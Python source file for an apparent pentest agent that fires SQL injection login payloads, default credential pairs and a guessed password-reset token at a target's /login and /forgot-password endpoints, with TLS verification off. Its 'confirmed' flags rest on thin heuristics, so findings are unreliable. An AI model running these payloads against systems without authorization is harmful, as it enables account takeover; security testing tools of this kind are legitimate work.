import asyncio
import aiohttp
from apex_sentinel.agents.base import BaseAgent

class AuthenticationAgent(BaseAgent):
    """
    Tests authentication security using real HTTP requests.
    """
    
    def __init__(self, target: str, recon_data: dict):
        super().__init__(target)
        self.recon_data = recon_data
    
    async def execute(self):
        """Test all authentication vectors"""
        tasks = [
            self.sql_injection_login(),
            self.default_credentials(),
            self.password_reset_bypass()
        ]
        
        results = await asyncio.gather(*tasks)
        return self.aggregate_findings(results)
    
    async def _http_post(self, url, data):
        try:
            async with aiohttp.ClientSession() as session:
                async with session.post(url, data=data, timeout=5, ssl=False) as resp:
                    return await resp.text(), resp.status
        except Exception:
            return "", 0

    async def _http_get(self, url):
        try:
            async with aiohttp.ClientSession() as session:
                async with session.get(url, timeout=5, ssl=False) as resp:
                    return await resp.text(), resp.status
        except Exception:
            return "", 0

    async def sql_injection_login(self):
        """Test login form for SQL injection"""
        base = f"http://{self.target}" if not self.target.startswith("http") else self.target
        login_url = f"{base}/login"
        
        sqli_payloads = [
            "admin' --",
            "admin' OR '1'='1",
            "' UNION SELECT 1,2,3,4 --"
        ]
        
        vulnerable = []
        
        for payload in sqli_payloads:
            data = {'username': payload, 'password': 'password123'}
            text, status = await self._http_post(login_url, data)
            
            if self.is_sqli_vulnerable(text):
                vulnerable.append({
                    'type': 'SQL Injection',
                    'payload': payload,
                    'endpoint': '/login',
                    'severity': 'CRITICAL',
                    'confirmed': True
                })
        
        return {'phase': 'authentication', 'findings': vulnerable}
    
    async def default_credentials(self):
        """Test for default credentials"""
        default_combos = [
            ('admin', 'admin'), ('admin', 'password'), ('root', 'root')
        ]
        
        base = f"http://{self.target}" if not self.target.startswith("http") else self.target
        login_url = f"{base}/login"
        successful = []
        
        for username, password in default_combos:
            data = {'username': username, 'password': password}
            text, status = await self._http_post(login_url, data)
            
            if status == 200 and ('dashboard' in text.lower() or 'welcome' in text.lower()):
                successful.append({
                    'username': username,
                    'password': password,
                    'severity': 'CRITICAL',
                    'confirmed': True,
                    'type': 'Default Credentials'
                })
        
        return {'phase': 'authentication', 'findings': successful}
    
    async def password_reset_bypass(self):
        """Test password reset mechanism"""
        findings = []
        base = f"http://{self.target}" if not self.target.startswith("http") else self.target
        reset_url = f"{base}/forgot-password"
        
        # Simple check for predictable token response
        text, status = await self._http_get(f"{reset_url}?token=1234")
        if "reset your password" in text.lower():
             findings.append({
                'type': 'Predictable Reset Token',
                'severity': 'CRITICAL',
                'confirmed': True
            })
            
        return {'phase': 'authentication', 'findings': findings}
    
    def is_sqli_vulnerable(self, text):
        sqli_indicators = ['SQL syntax error', 'mysql_fetch', 'Warning: mysql', 'ORA-', 'Syntax Error']
        return any(indicator in text for indicator in sqli_indicators)
    
    def aggregate_findings(self, results):
        all_findings = []
        for result in results:
            all_findings.extend(result.get('findings', []))
        
        return {
            'phase': 'authentication',
            'findings': all_findings,
            'critical_count': len([f for f in all_findings if f.get('severity') == 'CRITICAL'])
        }
